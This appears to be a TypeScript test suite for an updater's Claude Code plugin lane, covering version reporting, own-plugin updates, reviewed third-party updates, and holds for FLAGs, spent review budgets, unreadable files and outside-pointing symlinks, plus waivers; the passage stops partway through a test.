// The Claude Code plugins lane (claude-plugins.ts): report, own updates, reviewed third-party updates, holds and waivers.
import { chunkedReview } from "../../src/apply/chunked.ts";
import { unreadHold } from "../../src/apply/extensions/lane.ts";
import { renderDigest } from "../../src/host/digest.ts";
import { pluginsStep } from "../../src/apply/run-steps.ts";
import { describe, expect, test } from "bun:test";
import { chmodSync, mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir, userInfo } from "node:os";
import { join } from "node:path";
import { claudePluginsLane, gitSource, linkEscapes, sourceOwner, treeDiff, treeHash, verdictsPath, type ClaudePluginsConfig, type PluginEnv } from "../../src/apply/claude-plugins.ts";
import { readTreeAt, type TreeEntry } from "../../src/apply/tree.ts";
import type { Exec } from "../../src/apply/exec.ts";

const HOME = "/home.test";
const PROF = `${HOME}/.claude-example`;
const STATE = "/state.test";
const MK = `${PROF}/plugins/marketplaces`;
const SHA_OLD = "a".repeat(40);
const SHA_NEW = "b".repeat(40);
const enc = (s: string) => new TextEncoder().encode(s);
const file = (v: string | Uint8Array, mode = 0o644): TreeEntry => ({ kind: "file", mode, bytes: typeof v === "string" ? enc(v) : v });
const tree = (o: Record<string, string>) => new Map(Object.entries(o).map(([k, v]) => [k, file(v)]));

interface P {
  id: string;
  version: string;
  scope?: string;
  commit?: string;
  installPath?: string;
}
const installed = (ps: P[]) =>
  JSON.stringify({ version: 2, plugins: Object.fromEntries(ps.map((p) => [p.id, [{ scope: p.scope ?? "user", version: p.version, installPath: p.installPath ?? `${PROF}/plugins/cache/${p.id.split("@")[1]}/${p.id.split("@")[0]}/${p.version}`, ...(p.commit ? { gitCommitSha: p.commit } : {}) }]])) });

/** A profile: two marketplaces, own-mkt (a directory source) and third-mkt (github, owner example-other). */
function world(o: { profiles?: string[]; plugins: P[]; entries: Record<string, unknown[]>; files?: Record<string, string>; trees?: Record<string, Map<string, TreeEntry>>; rc?: Record<string, number>; out?: Record<string, string>; ownOwners?: string[]; dryRun?: boolean; judge?: (a: { id: string; upgrade: string; head: string; tail: string; diff: string }) => Promise<{ approved: boolean; reason?: string; noVerdict?: true }>; review?: boolean; verdict?: { approved: boolean; reason?: string; noVerdict?: true }; afterUpdate?: (id: string) => P | undefined; landed?: Map<string, TreeEntry>; updateRc?: number; readTree?: PluginEnv["readTree"]; ownDirs?: string[]; real?: Record<string, string>; clobberOld?: Map<string, TreeEntry>; deny?: string[]; dirs?: Record<string, string[] | undefined>; envExtra?: Partial<PluginEnv>; stopping?: boolean; failWrite?: string; plists?: Record<string, Record<string, unknown> | undefined> }) {
  const files = new Map<string, string>(Object.entries({
    [`${PROF}/plugins/installed_plugins.json`]: installed(o.plugins),
    [`${PROF}/plugins/known_marketplaces.json`]: JSON.stringify({
      "own-mkt": { source: { source: "directory", path: "/srv.test/own" }, installLocation: `${MK}/own-mkt` },
      "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, installLocation: `${MK}/third-mkt` },
    }),
    ...Object.fromEntries(Object.entries(o.entries).map(([m, list]) => [`${MK}/${m}/.claude-plugin/marketplace.json`, JSON.stringify({ name: m, plugins: list })])),
    ...(o.files ?? {}),
  }));
  const trees = new Map(Object.entries(o.trees ?? {}));
  const calls: string[] = [];
  const envs: (Record<string, string> | undefined)[] = [];
  const reviews: string[] = [];
  const notices: string[] = [];
  const sides: string[] = [];
  const x: Exec = async (argv, eo) => {
    const line = argv.join(" ");
    calls.push(line);
    envs.push(eo?.env);
    if (o.rc?.[line] !== undefined) return { rc: o.rc[line]!, out: "", err: "boom" };
    if (o.out?.[line] !== undefined) return { rc: 0, out: o.out[line]!, err: "" };
    const up = line.match(/^claude plugin update (\S+) --scope user$/);
    if (up) {
      const now = o.afterUpdate?.(up[1]!);
      if (now) {
        const ps = o.plugins.map((p) => (p.id === now.id ? now : p));
        files.set(`${PROF}/plugins/installed_plugins.json`, installed(ps));
        if (o.landed) trees.set(now.installPath ?? `${PROF}/plugins/cache/${now.id.split("@")[1]}/${now.id.split("@")[0]}/${now.version}`, o.landed);
        const was = o.plugins.find((p) => p.id === now.id)!;
        if (o.clobberOld) trees.set(was.installPath ?? `${PROF}/plugins/cache/${was.id.split("@")[1]}/${was.id.split("@")[0]}/${was.version}`, o.clobberOld);
      }
      return { rc: o.updateRc ?? 0, out: "updated\n", err: "" };
    }
    if (argv[0] === "git" && argv.includes("rev-parse")) return { rc: 0, out: `${SHA_NEW}\n`, err: "" };
    return { rc: 0, out: "", err: "" };
  };
  const log: string[] = [];
  const env: PluginEnv = {
    x, claude: "claude", home: HOME, stateDir: STATE, dryRun: !!o.dryRun, stopping: () => false, host: "hosta", log,
    readText: async (p) => files.get(p),
    // As the real fs: readText cannot tell an unreadable file from a missing one; readState throws on anything but a missing file.
    readState: async (p) => {
      if (o.deny?.includes(p)) throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" });
      return files.get(p);
    },
    listDirStrict: async (d) => (o.dirs && d in o.dirs ? o.dirs[d] : []),
    plistJson: async (p) => o.plists?.[p],
    realpath: async (p) => o.real?.[p] ?? p,
    writeText: async (p, t) => {
      if (o.failWrite === p) throw new Error("EROFS: read-only file system");
      files.set(p, t);
    },
    readTree: async (d, side) => (sides.push(`${side ?? "candidate"} ${d}`), trees.has(d) ? { ok: true, files: trees.get(d)! } : o.readTree ? o.readTree(d) : { ok: false, why: "missing" }),
    review: async (a) => (reviews.push(a.diff), o.judge ? o.judge(a) : (o.verdict ?? { approved: true })),
    notify: async (t) => void notices.push(t),
    managedSettings: MANAGED,
    ...o.envExtra,
  };
  if (o.stopping) env.stopping = () => true;
  const cfg: ClaudePluginsConfig = { profiles: o.profiles ?? ["~/.claude-example"], ownOwners: o.ownOwners ?? [], ownDirs: o.ownDirs ?? ["/srv.test/own"], review: o.review ?? true };
  return { cfg, env, calls, envs, reviews, notices, files, log, sides, go: () => claudePluginsLane(cfg, env) };
}
const MANAGED = "/managed.test/managed-settings.json";
const KNOWN = `${PROF}/plugins/known_marketplaces.json`;
const SETTINGS = `${PROF}/settings.json`;
const known = (extra: Record<string, unknown> = {}) =>
  JSON.stringify({
    "own-mkt": { source: { source: "directory", path: "/srv.test/own" }, installLocation: `${MK}/own-mkt` },
    "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, installLocation: `${MK}/third-mkt` },
    ...extra,
  });
const cache = (id: string, v: string) => `${PROF}/plugins/cache/${id.split("@")[1]}/${id.split("@")[0]}/${v}`;

describe("report", () => {
  test("a plugin whose marketplace copy has a newer plugin.json is behind: a freshness entry and, in a dry run, a behind part with no refresh", async () => {
    // Fails on: `latest.version !== p.version` in claudePluginsLane (claude-plugins.ts): a newer copy read as current.
    const w = world({
      dryRun: true,
      plugins: [{ id: "tool@own-mkt", version: "1.0.0" }, { id: "same@own-mkt", version: "2.0.0" }],
      entries: { "own-mkt": [{ name: "tool", source: "./plugins/tool" }, { name: "same", source: "./plugins/same", version: "2.0.0" }] },
      files: { [`${MK}/own-mkt/plugins/tool/.claude-plugin/plugin.json`]: JSON.stringify({ name: "tool", version: "1.1.0" }) },
    });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 1 current; tool@own-mkt 1.0.0 -> 1.1.0 behind (dry run)"]);
    expect(r.seen).toEqual([{ kind: "plugin", name: ".claude-example:tool@own-mkt", from: "1.0.0", to: "1.1.0" }]);
    expect(r.complete).toBe(true);
    // Fails on: the dryRun check before the marketplace refresh: a dry run changed the catalog.
    expect(w.calls.filter((c) => c.includes("marketplace update"))).toEqual([]);
  });

  test("with no version anywhere, a plugin kept in its marketplace is named by the checkout's commit", async () => {
    // Fails on: the rev-parse fallback in latestOf: a git-versioned plugin read as unknown.
    const w = world({ dryRun: true, plugins: [{ id: "tool@own-mkt", version: SHA_OLD.slice(0, 12) }], entries: { "own-mkt": [{ name: "tool", source: "./plugins/tool" }] } });
    const r = await w.go();
    expect(r.seen[0]!.to).toBe(SHA_NEW.slice(0, 12));
    expect(w.calls).toContain(`git -C ${MK}/own-mkt rev-parse HEAD`);
  });

  test("an external plugin is compared by commit: ls-remote of its ref against the installed gitCommitSha", async () => {
    // Fails on: the commit comparison `latest.commit !== p.commit`: a moved repository read as current.
    const w = world({
      dryRun: true,
      plugins: [{ id: "ext@third-mkt", version: "0.1.0", commit: SHA_OLD }, { id: "pinned@third-mkt", version: "0.2.0", commit: SHA_NEW }],
      entries: { "third-mkt": [{ name: "ext", source: { source: "url", url: "https://example.test/ext.git", ref: "main" } }, { name: "pinned", source: { source: "github", repo: "example-other/pinned", sha: SHA_NEW } }] },
      out: { "git ls-remote -- https://example.test/ext.git main": `${SHA_NEW}\trefs/heads/main\n` },
    });
    const r = await w.go();
    expect(r.rows).toEqual([`.claude-example: 1 current; ext@third-mkt 0.1.0 -> ${SHA_NEW.slice(0, 12)} behind (dry run)`]);
    // The pinned sha is read from the entry: no ls-remote for it.
    expect(w.calls.filter((c) => c.startsWith("git ls-remote"))).toEqual(["git ls-remote -- https://example.test/ext.git main"]);
  });

  test("a local-scope install is counted and named as not checked, with project scope", async () => {
    // Fails on: the scope label of the skipped count in inventory (claude.ts): a local-scope plugin was called project-scope.
    const mk = { entries: { "own-mkt": [{ name: "a", source: "./a", version: "1.0.0" }] } };
    const local = world({ ...mk, plugins: [{ id: "a@own-mkt", version: "1.0.0" }, { id: "b@own-mkt", version: "1.0.0", scope: "local" }] });
    expect((await local.go()).rows).toEqual([".claude-example: 1 current; 1 local-scope not checked"]);
    const both = world({ ...mk, plugins: [{ id: "a@own-mkt", version: "1.0.0" }, { id: "b@own-mkt", version: "1.0.0", scope: "local" }, { id: "c@own-mkt", version: "1.0.0", scope: "project" }] });
    expect((await both.go()).rows).toEqual([".claude-example: 1 current; 2 local/project-scope not checked"]);
  });

  test("a scope label with a semicolon cannot split the part", async () => {
    // Fails on: partText around the scope label in inventory (claude.ts): a "; " in a scope name split the summary part.
    const w = world({ entries: { "own-mkt": [{ name: "a", source: "./a", version: "1.0.0" }] }, plugins: [{ id: "a@own-mkt", version: "1.0.0" }, { id: "b@own-mkt", version: "1.0.0", scope: "x; y" }] });
    expect((await w.go()).rows).toEqual([".claude-example: 1 current; 1 x, y-scope not checked"]);
  });

  test("an npm source and an unknown marketplace are unknown; a project-scope install is counted, not checked", async () => {
    // Fails on: the gitSource check in latestOf: an npm source compared as if current.
    const w = world({
      dryRun: true,
      plugins: [{ id: "pkg@third-mkt", version: "1.0.0" }, { id: "gone@nowhere", version: "1.0.0" }, { id: "proj@own-mkt", version: "1.0.0", scope: "project" }],
      entries: { "third-mkt": [{ name: "pkg", source: { source: "npm", package: "example-pkg" } }] },
    });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; pkg@third-mkt unknown (npm source not handled); gone@nowhere unknown (marketplace not known); 1 project-scope not checked"]);
    expect(r.seen).toEqual([]);
  });

  test("a marketplace refresh that fails is one FAILED part, its plugins are left out and the lane is not complete", async () => {
    // Fails on: the refresh rc check in profile(): a failed refresh compared plugins against a stale catalog as if checked.
    const w = world({
      plugins: [{ id: "a@third-mkt", version: "1.0.0" }, { id: "b@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "a", source: "./a", version: "1.1.0" }, { name: "b", source: "./b", version: "1.1.0" }] },
      rc: { "claude plugin marketplace update third-mkt": 1 },
    });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: marketplace third-mkt FAILED (refresh rc=1: boom); 0 current"]);
    expect(r.failed).toEqual(["plugin:.claude-example:marketplace:third-mkt"]);
    expect(r.complete).toBe(false);
    // One refresh per marketplace, with the profile's config dir.
    expect(w.calls.filter((c) => c.includes("marketplace update"))).toEqual(["claude plugin marketplace update third-mkt"]);
    expect(w.envs[0]).toMatchObject({ CLAUDE_CONFIG_DIR: PROF });
  });

  test("a profile with no installed_plugins.json says so and is not complete", async () => {
    const w = world({ plugins: [], entries: {} });
    w.files.delete(`${PROF}/plugins/installed_plugins.json`);
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: no plugins/installed_plugins.json"]);
    expect(r.complete).toBe(false);
  });
});

describe("apply", () => {
  const ownWorld = (extra: Partial<Parameters<typeof world>[0]> = {}) =>
    world({
      plugins: [{ id: "tool@own-mkt", version: "1.0.0" }],
      entries: { "own-mkt": [{ name: "tool", source: "./tool", version: "1.1.0" }] },
      afterUpdate: (id) => ({ id, version: "1.1.0" }),
      ...extra,
    });

  test("an own plugin updates with no review, in its profile, and asks for a restart", async () => {
    // Fails on: the `own` branch in applyOne: an own plugin was sent to the reviewer.
    const w = ownWorld();
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; tool@own-mkt 1.0.0 -> 1.1.0 updated; restart sessions to apply"]);
    expect(r.updated).toEqual([{ name: ".claude-example:tool@own-mkt", from: "1.0.0", to: "1.1.0" }]);
    expect(w.reviews).toEqual([]);
    const i = w.calls.indexOf("claude plugin update tool@own-mkt --scope user");
    expect(i).toBeGreaterThan(-1);
    expect(w.envs[i]).toMatchObject({ CLAUDE_CONFIG_DIR: PROF });
  });

  test("a github marketplace counts as own when its owner is listed in ownOwners", async () => {
    // Fails on: the ownOwners lookup in parseMarketplaces: a listed owner's plugin was reviewed.
    const w = world({ ownOwners: ["Example-Other"], plugins: [{ id: "t@third-mkt", version: "1.0.0" }], entries: { "third-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] }, afterUpdate: (id) => ({ id, version: "1.1.0" }) });
    const r = await w.go();
    expect(r.updated.length).toBe(1);
    expect(w.reviews).toEqual([]);
  });

  test("an update that leaves the version is FAILED", async () => {
    // Fails on: `after.version === p.version` in applyOne: an update that did nothing read as updated.
    const w = ownWorld({ afterUpdate: () => undefined });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; tool@own-mkt FAILED (update left 1.0.0)"]);
    expect(r.failed).toEqual(["plugin:.claude-example:tool@own-mkt"]);
  });

  test("report only (review false) updates nothing", async () => {
    const w = ownWorld({ review: false });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; tool@own-mkt 1.0.0 -> 1.1.0 behind (report only)"]);
    expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
  });

  const OLD = tree({ "a.md": "one\n", ".claude-plugin/plugin.json": '{"version":"1.0.0"}\n' });
  const NEW = tree({ "a.md": "two\n", ".claude-plugin/plugin.json": '{"version":"1.1.0"}\n', "hooks/run.sh": "echo hi\n" });
  const thirdWorld = (extra: Partial<Parameters<typeof world>[0]> = {}) =>
    world({
      plugins: [{ id: "t@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "1.1.0" }),
      landed: NEW,
      ...extra,
    });

  describe("a review that runs out of its time budget three runs in a row (OUP-794)", () => {
    const spent = { approved: false, reason: "review time budget (900000 ms) spent: manual review", noVerdict: true as const, spent: true as const };
    const down = { approved: false, reason: "[no review output: reviewer unavailable]", noVerdict: true as const };
    const HELD = "held (review FLAG: review time budget spent 3 runs in a row: held for a person)";
    const script = (...answers: object[]) => {
      let n = 0;
      return thirdWorld({ judge: async () => (answers[n++] ?? spent) as never });
    };
    const stored = (w: ReturnType<typeof thirdWorld>) => JSON.parse(w.files.get(verdictsPath(STATE))!).entries;
    const entry = (runs: unknown, extra: object = {}) => ({ id: "t@third-mkt", sha256: treeHash(NEW), verdict: "SPENT", runs, at: "2026-12-09T00:00:00Z", format: 1, ...extra });
    const preload = (...entries: object[]) => ({ files: { [verdictsPath(STATE)]: JSON.stringify({ entries }) } });

    test("the first two runs count it and read it again, the third holds it, and no later run reads it", async () => {
      const w = script();
      for (const runs of [1, 2]) {
        const r = await w.go();
        expect(r.rows[0]).toContain("held (review FLAG: review time budget [900000 ms] spent: manual review)");
        expect(stored(w)).toEqual([expect.objectContaining({ id: "t@third-mkt", sha256: treeHash(NEW), verdict: "SPENT", runs })]);
      }
      expect((await w.go()).rows[0]).toContain(HELD);
      expect(stored(w)).toEqual([expect.objectContaining({ verdict: "SPENT", runs: 3 })]);
      const fourth = await w.go();
      expect(fourth.rows[0]).toContain(HELD);
      expect(fourth.updated).toEqual([]);
      expect(w.reviews.length).toBe(3);
    });

    test("a run that ends any other way starts the count again", async () => {
      const w = script(spent, spent, down, spent, spent);
      for (let i = 0; i < 5; i++) await w.go();
      expect(w.reviews.length).toBe(5);
      expect(stored(w)).toEqual([expect.objectContaining({ verdict: "SPENT", runs: 2 })]);
    });

    for (const [name, answer, verdict] of [["an APPROVE", { approved: true }, "APPROVE"], ["a FLAG", { approved: false, reason: "quoted line" }, "FLAG"]] as const) {
      test(`${name} replaces the count`, async () => {
        const w = thirdWorld({ judge: async () => answer as never, ...preload(entry(2)) });
        await w.go();
        expect(stored(w)).toEqual([expect.objectContaining({ verdict })]);
      });
    }

    test("two profiles with the same candidate are one read and one count in a run", async () => {
      const second = "/home.test/.claude-second";
      const at = cache("t@third-mkt", "1.0.0");
      const w = thirdWorld({
        profiles: ["~/.claude-example", "~/.claude-second"],
        judge: async () => spent as never,
        files: {
          [`${second}/plugins/installed_plugins.json`]: installed([{ id: "t@third-mkt", version: "1.0.0", installPath: at }]),
          [`${second}/plugins/known_marketplaces.json`]: known(),
        },
      });
      const r = await w.go();
      expect(r.held.length).toBe(2);
      expect(w.reviews.length).toBe(1);
      expect(stored(w)).toEqual([expect.objectContaining({ runs: 1 })]);
    });

    // Another run of the lane writes the store while this run's review is out.
    const meanwhile = (other: string, answer: object, before: object[] = []) => {
      const w: ReturnType<typeof thirdWorld> = thirdWorld({ judge: async () => (w.files.set(verdictsPath(STATE), other), answer as never), ...preload(...before) });
      return w;
    };
    const verdict = (v: "FLAG" | "APPROVE") => entry(undefined, { verdict: v, ...(v === "FLAG" ? { reason: "review FLAG: quoted line" } : {}) });

    for (const [name, theirs, answer] of [
      ["a spent count never replaces a FLAG", verdict("FLAG"), spent],
      ["a spent count never replaces an APPROVE", verdict("APPROVE"), spent],
      ["a review that got no verdict does not remove a FLAG", verdict("FLAG"), down],
      ["an APPROVE never replaces a FLAG", verdict("FLAG"), { approved: true }],
    ] as const) {
      test(`${name} another run stored meanwhile`, async () => {
        const w = meanwhile(JSON.stringify({ entries: [theirs] }), answer, [entry(2)]);
        await w.go();
        expect(stored(w)).toEqual([JSON.parse(JSON.stringify(theirs))]);
      });
    }

    test("what another run stored for another candidate meanwhile is kept", async () => {
      const theirs = entry(undefined, { verdict: "FLAG", sha256: "c".repeat(64) });
      const w = meanwhile(JSON.stringify({ entries: [theirs] }), spent);
      await w.go();
      expect(stored(w)).toEqual([JSON.parse(JSON.stringify(theirs)), expect.objectContaining({ sha256: treeHash(NEW), runs: 1 })]);
    });

    test("a store that stopped being a verdict list meanwhile is not written over, and the run says so", async () => {
      const w = meanwhile("not json", spent);
      await w.go();
      expect(w.files.get(verdictsPath(STATE))).toBe("not json");
      expect(w.log.join("\n")).toContain("WARNING: could not write");
    });

    test("a held candidate is not dropped by newer entries while it stands", async () => {
      const newer = Array.from({ length: 499 }, (_, i) => entry(undefined, { id: `p${i}@third-mkt`, verdict: "APPROVE" }));
      const w = thirdWorld({ ...preload(entry(3), ...newer) });
      await w.go();
      expect(stored(w).at(-1)).toMatchObject({ id: "t@third-mkt", runs: 3 });
    });

    test("a count below one is not one", async () => {
      const w = thirdWorld({ judge: async () => spent as never, ...preload(entry(-5)) });
      await w.go();
      expect(stored(w)).toEqual([expect.objectContaining({ runs: 1 })]);
    });

    test("a count is one plugin's: the same tree under another name is read", async () => {
      const w = thirdWorld({ judge: async () => spent as never, ...preload(entry(3, { id: "u@third-mkt" })) });
      await w.go();
      expect(w.reviews.length).toBe(1);
    });

    test("two profiles with different candidates of one plugin are each read and counted", async () => {
      const second = "/home.test/.claude-second";
      const mk = `${second}/plugins/marketplaces/third-mkt`;
      const w = thirdWorld({
        profiles: ["~/.claude-example", "~/.claude-second"],
        judge: async () => spent as never,
        trees: { [`${MK}/third-mkt/t`]: NEW, [`${mk}/t`]: new Map([...NEW, ["more.md", file("more")]]), [cache("t@third-mkt", "1.0.0")]: OLD },
        files: {
          [`${second}/plugins/installed_plugins.json`]: installed([{ id: "t@third-mkt", version: "1.0.0", installPath: cache("t@third-mkt", "1.0.0") }]),
          [`${second}/plugins/known_marketplaces.json`]: JSON.stringify({ "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, installLocation: mk } }),
          [`${mk}/.claude-plugin/marketplace.json`]: JSON.stringify({ name: "third-mkt", plugins: [{ name: "t", source: "./t", version: "1.1.0" }] }),
        },
      });
      await w.go();
      expect(w.reviews.length).toBe(2);
      expect(stored(w).map((e: { runs: number }) => e.runs)).toEqual([1, 1]);
    });

    test("another candidate of the same plugin starts at one", async () => {
      const w = thirdWorld({ judge: async () => spent as never, ...preload(entry(2, { sha256: "c".repeat(64) })) });
      await w.go();
      expect(stored(w)).toContainEqual(expect.objectContaining({ sha256: treeHash(NEW), runs: 1 }));
    });

    test("a waiver for the held candidate releases it with no review", async () => {
      const waiver = { eco: "claude-plugin", name: "t@third-mkt", version: "1.1.0", sha256: treeHash(NEW), reason: "read it", who: "someone", at: "2026-12-09T00:00:00Z" };
      const w = thirdWorld({ files: { [verdictsPath(STATE)]: JSON.stringify({ entries: [entry(3)] }), [`${STATE}/waivers.json`]: JSON.stringify([waiver]) } });
      expect((await w.go()).updated.length).toBe(1);
      expect(w.reviews).toEqual([]);
    });

    for (const [name, e] of [["a count that is no number", entry("3")], ["a count of zero", entry(0)], ["a count made for another diff format", entry(3, { format: 0 })]] as const) {
      test(`${name} is not one`, async () => {
        const w = thirdWorld({ judge: async () => spent as never, ...preload(e) });
        await w.go();
        expect(w.reviews.length).toBe(1);
        expect(stored(w)).toEqual([expect.objectContaining({ runs: 1 })]);
      });
    }
  });

  describe("files that cannot be read as text (OUP-780)", () => {
    const bytes = new Uint8Array([0xff, 0x00]);
    const withFiles = (paths: string[], mode = 0o644, b = bytes) => new Map([...NEW, ...paths.map((p) => [p, file(b, mode)] as const)]);
    const world2 = (now: Map<string, TreeEntry>, old = OLD, extra: Partial<Parameters<typeof thirdWorld>[0]> = {}) => thirdWorld({ trees: { [`${MK}/third-mkt/t`]: now, [cache("t@third-mkt", "1.0.0")]: old }, landed: now, ...extra });
    const one = withFiles(["data.bin"]);
    const link = (target: string): TreeEntry => ({ kind: "link", target });
    const dir = (mode: number): TreeEntry => ({ kind: "dir", mode });
    const kept: [string, TreeEntry] = ["assets/data.bin", file(bytes)];
    const tree = (...e: [string, TreeEntry][]) => new Map<string, TreeEntry>([...OLD, ...e]);

    for (const [name, now, old] of [
      ["added", one, OLD],
      ["changed", one, tree(["data.bin", file("0\n")])],
      ["changed only in its mode", withFiles(["data.bin"], 0o755), tree(["data.bin", file(bytes)])],
      ["not valid UTF-8, with no zero byte", withFiles(["data.bin"], 0o644, new Uint8Array([0xff, 0xfe, 0x41])), OLD],
      ["kept while other files change", one, tree(["data.bin", file(bytes)])],
    ] as const) {
      test(`one that is ${name} holds the update before any review`, async () => {
        const w = world2(now, old);
        const r = await w.go();
        expect(w.reviews).toEqual([]);
        expect(r.updated).toEqual([]);
        expect(r.rows[0]).toContain(`held (data.bin cannot be read as text, agent to read) waive sha256 ${treeHash(now)}`);
        expect(w.log.join("\n")).toContain("held: 1 file cannot be read as text: data.bin; to take it");
        expect(w.files.get(verdictsPath(STATE))).toBeUndefined();
      });
    }

    // One difference each.
    for (const [n, before, after, readme] of [
      [1, [kept], [kept, ["l.js", link("assets/data.bin")]], true],
      [2, [kept, ["s", link("assets")]], [kept, ["s", dir(0o755)]], true],
      [3, [kept, ["b", dir(0o600)]], [kept, ["b", dir(0o755)]], false],
      [4, [kept, ["gone.md", file("x\n")]], [kept], false],
      [5, [["assets/icon.png", file(bytes)]], [["assets/icon.png", file(bytes)]], true],
    ] as [number, [string, TreeEntry][], [string, TreeEntry][], boolean][]) {
      test(`stricter handling, difference ${n}`, async () => {
        const w = world2(readme ? new Map<string, TreeEntry>([...NEW, ...after]) : tree(...after), tree(...before));
        const r = await w.go();
        expect(w.reviews).toEqual([]);
        expect(r.updated).toEqual([]);
        expect(r.rows[0]).toContain("cannot be read as text, agent to read) waive sha256");
      });
    }

    test("a tree that is the same is not held", () => {
      expect(unreadHold(one, new Map(one))).toBeUndefined();
    });

    for (const [name, version, sum] of [
      ["another version of the same tree", "1.0.9", treeHash(one)],
      ["the same version with another tree", "1.1.0", treeHash(withFiles(["data.bin"], 0o755))],
    ] as const) {
      test(`a waiver is for one version and one sum, not ${name}`, async () => {
        const waiver = { eco: "claude-plugin", name: "t@third-mkt", version, sha256: sum, reason: "read it", who: "someone", at: "2026-12-09T00:00:00Z" };
        const r = await world2(one, OLD, { files: { [`${STATE}/waivers.json`]: JSON.stringify([waiver]) } }).go();
        expect(r.updated).toEqual([]);
        expect(r.rows[0]).toContain("data.bin cannot be read as text");
      });
    }

    test("an update that removes the last such file is reviewed", async () => {
      const w = world2(NEW, tree(["data.bin", file(bytes)]));
      expect((await w.go()).updated.length).toBe(1);
      expect(w.reviews.length).toBe(1);
    });

    test("every such file is named in the run log, the added and changed ones first", async () => {
      const paths = ["a.bin", `${"d/".repeat(120)}b.bin`, "e (1); f.bin"];
      const old = tree(["kept.bin", file(bytes)]);
      const w = world2(new Map([...withFiles(paths), ["kept.bin", file(bytes)]]), old);
      const r = await w.go();
      expect(r.rows[0]).toContain("held (a.bin +3 cannot be read as text, agent to read) waive");
      expect(w.log.join("\n")).toContain(`4 files cannot be read as text: a.bin, ${paths[1]}, e [1], f.bin, kept.bin; to take it`);
    });

    test("the row names one file in safe characters, its end kept", async () => {
      const first = async (p: string) => (await world2(withFiles([p])).go()).rows[0];
      expect(await first("do this (now); please.bin")).toContain("held (o_this__now___please.bin cannot");
      expect(await first(`${"d/".repeat(60)}last.bin`)).toContain(`held (${"d/".repeat(8)}last.bin cannot`);
    });

    test("an update held for a link out of the plugin still names such a file", async () => {
      const r = await world2(new Map([...one, ["out", link("../../elsewhere")]])).go();
      expect(r.rows[0]).toContain("held (data.bin cannot be read as text, agent to read, symlink out points outside the plugin) waive sha256");
    });

    test("a long hold is one short line in the row and the digest, which keeps the waiver (OUP-799)", async () => {
      const paths = Array.from({ length: 300 }, (_, i) => `assets/image-${i}.bin`);
      const now = withFiles([...paths, "z/last.bin"]);
      const w = world2(now);
      const r = await w.go();
      expect(r.rows[0]).toContain(`held (assets/image-0.bin +300 cannot be read as text, agent to read) waive sha256 ${treeHash(now)}`);
      const line = w.log.find((l) => l.includes("held: 301 files cannot be read as text: "))!;
      for (const p of [...paths, "z/last.bin"]) expect(line).toContain(p);
      const d = renderDigest({ host: "studio", date: "2026-11-03", log: `=== studio summary ===\n  brew: nothing to update\n  npm:  nothing to update\n  plugins: ${r.rows[0]}\n` });
      expect(d).toContain("(.claude-example, Claude Code plugin): assets/image-0.bin +300 cannot be read as text, agent to read\n");
      expect(d).toContain("t@third-mkt (.claude-example): an agent reads the held files in the run log; to take it, `oupdate waive add");
      expect(d).toContain(treeHash(now));
      expect(d).not.toContain("read the plugin diff");
    });

    test("an APPROVE stored for the same candidate does not release it", async () => {
      const store = JSON.stringify({ entries: [{ id: "t@third-mkt", sha256: treeHash(one), verdict: "APPROVE", format: 1, at: "2026-12-09T00:00:00Z" }] });
      const w = world2(one, OLD, { files: { [verdictsPath(STATE)]: store } });
      const r = await w.go();
      expect(r.updated).toEqual([]);
      expect(r.rows[0]).toContain("data.bin cannot be read as text");
    });

    test("a waiver for the candidate's hash releases it with no review", async () => {
      const waiver = { eco: "claude-plugin", name: "t@third-mkt", version: "1.1.0", sha256: treeHash(one), reason: "read it", who: "someone", at: "2026-12-09T00:00:00Z" };
      const w = world2(one, OLD, { files: { [`${STATE}/waivers.json`]: JSON.stringify([waiver]) } });
      const r = await w.go();
      expect(w.reviews).toEqual([]);
      expect(r.updated.length).toBe(1);
    });

  });

  test("a third-party plugin is reviewed as a file diff; APPROVE updates it, the landed tree matches, and the verdict is kept", async () => {
    // Fails on: the review call in decide(): a third-party plugin updated unreviewed.
    const w = thirdWorld();
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; t@third-mkt 1.0.0 -> 1.1.0 updated; restart sessions to apply"]);
    expect(w.reviews.length).toBe(1);
    expect(w.reviews[0]).toContain("=== hooks/run.sh (status: added) ===");
    expect(w.reviews[0]).toContain("=== a.md (status: modified) ===");
    const store = JSON.parse(w.files.get(verdictsPath(STATE))!);
    expect(store.entries).toMatchObject([{ id: "t@third-mkt", sha256: treeHash(NEW), verdict: "APPROVE" }]);
  });

  test("a FLAG holds the plugin with its waiver hash, updates nothing, and the stored FLAG is not reviewed again", async () => {
    // Fails on: the `!ok.approved` hold in applyOne: a FLAGged plugin was updated.
    const w = thirdWorld({ verdict: { approved: false, reason: "quoted line", findings: "quoted line" } as { approved: boolean; reason: string } });
    // OUP-914: a waiver skips the review, so it may be offered only where a review was completed.
    for (const [kind, verdict, want] of [
      ["no reviewer", { approved: false, reason: "reviewer unavailable", noVerdict: true }, false],
      ["out of time", { approved: false, reason: "time", noVerdict: true, spent: true }, false],
      ["nothing asked", { approved: false, reason: "diff too large", calls: 0 }, false],
      ["a bare FLAG", { approved: false, reason: "FLAG", calls: 1 }, true],
      ["stopped on the first of four chunks", { approved: false, reason: "FLAG (chunk 1/4)", calls: 1, partial: true }, false],
    ] as const) {
      const one = thirdWorld({ verdict: verdict as { approved: boolean; reason: string } });
      const got = [(await one.go()).canAllow?.get(".claude-example:t@third-mkt"), (await one.go()).canAllow?.get(".claude-example:t@third-mkt")];
